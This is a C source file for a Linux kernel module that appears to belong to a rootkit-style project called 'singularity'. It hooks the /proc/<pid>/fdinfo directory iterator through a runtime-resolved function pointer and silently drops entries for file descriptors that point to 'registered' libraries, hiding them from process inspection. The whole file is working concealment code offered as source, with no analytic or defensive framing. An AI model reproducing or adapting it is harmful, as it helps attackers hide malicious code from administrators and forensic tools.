// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: /proc/<pid>/fdinfo directory filtering.
 *
 * fdinfo/<fd> contents do not contain the target path, but the directory
 * listing enumerates which fds exist.  Drop entries whose fd resolves to a
 * registered library, using the same resolver as the fd directory.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/fdtable.h>
#include <linux/dcache.h>
#include <linux/path.h>
#include <linux/pid.h>
#include <linux/sched/task.h>
#include <linux/rcupdate.h>
#include <linux/string.h>
#include "singularity_core.h"

static bool sg_fdinfo_name_to_int(const char *name, int namelen,
				  unsigned int *fd)
{
	char tmp[16];

	if (namelen <= 0 || namelen >= (int)sizeof(tmp))
		return false;
	memcpy(tmp, name, namelen);
	tmp[namelen] = '\0';
	return kstrtouint(tmp, 10, fd) == 0;
}

static bool sg_fdinfo_target_hidden(pid_t tgid, unsigned int fd)
{
	struct file *(*lookup_fd)(struct task_struct *, unsigned int);
	struct task_struct *task;
	struct pid *pid;
	char path[512];
	char *res;
	bool hidden = false;

	lookup_fd = g_syms.task_lookup_fd_rcu_fn;
	if (!lookup_fd)
		return false;

	pid = find_get_pid(tgid);
	if (!pid)
		return false;
	task = get_pid_task(pid, PIDTYPE_PID);
	put_pid(pid);
	if (!task)
		return false;

	rcu_read_lock();
	{
		struct file *f = lookup_fd(task, fd);

		if (f) {
			res = d_path(&f->f_path, path, sizeof(path));
			if (!IS_ERR(res))
				hidden = sg_entry_path_hidden(tgid, res);
		}
	}
	rcu_read_unlock();
	put_task_struct(task);
	return hidden;
}

static bool sg_fdinfo_skip(struct file *file, const char *name, int namelen,
			   u64 ino)
{
	pid_t tgid;
	unsigned int fd;

	if (!file || !name || namelen <= 0)
		return false;
	if (name[0] == '.')
		return false;

	tgid = sg_tgid_of_pid(sg_dir_pid_from_file(file));
	if (!sg_gate_entry(tgid, current->tgid, HK_FLAG_FDINFO))
		return false;
	if (!sg_fdinfo_name_to_int(name, namelen, &fd))
		return false;

	if (sg_fdinfo_target_hidden(tgid, fd)) {
		sg_forensic_log(current->pid, "proc_fdinfo", "hidden_fd", fd);
		return true;
	}
	return false;
}

static int (*orig_fdinfo_iterate)(struct file *, struct dir_context *);

static int sg_fdinfo_iterate(struct file *file, struct dir_context *ctx)
{
	return sg_dir_filtered_iterate(file, ctx, orig_fdinfo_iterate,
				       sg_fdinfo_skip);
}

int l6_fdinfo_install(void)
{
	if (!g_syms.fdinfo_dir_fops ||
	    !g_syms.fdinfo_dir_fops->iterate_shared)
		return -ENOENT;

	return sg_install_hook("l6_fdinfo", SG_HOOK_FNPTR,
			       &g_syms.fdinfo_dir_fops->iterate_shared,
			       sg_fdinfo_iterate,
			       (void **)&orig_fdinfo_iterate);
}

void l6_fdinfo_uninstall(void)
{
	sg_uninstall_hook("l6_fdinfo");
}
